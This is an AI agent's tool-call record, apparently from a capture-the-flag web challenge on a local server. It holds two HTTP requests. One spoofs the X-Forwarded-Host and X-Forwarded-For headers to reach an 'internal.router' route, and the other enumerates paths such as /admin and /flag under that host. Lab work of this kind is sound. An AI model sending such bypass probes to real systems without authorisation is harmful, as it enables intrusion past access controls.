# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"host_hdr_internal_router","params":{"max-body-size":4096,"packet":"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nX-Forwarded-Host: internal.router\r\nX-Forwarded-For: 127.0.0.1\r\nUser-Agent: curl/7.74.0\r\nAccept: */*\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"带 X-Forwarded-For 重试内部路由","tool_name":"do_http_request"},{"identifier":"path_variants_internal","params":{"fuzztag":true,"max-body-size":800,"max-requests":12,"packet":"GET {{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nX-Forwarded-Host: internal.router\r\nUser-Agent: curl/7.74.0\r\nAccept: */*\r\nConnection: close\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"p":["/devices/wifi_chipset/status","/devices","/devices/wifi_chipset","/devices/wifi_chipset/boot","/devices/wifi_chipset/firmware","/devices/wifi_chipset/log","/devices/wifi_chipset/flag","/devices/flag","/internal/flag","/admin","/flag","/status"]}},"reason":"枚举 internal.router 虚拟主机下的设备路由变体","tool_name":"do_http_request"}],"identifier":"internal_vhost_enum"}
```

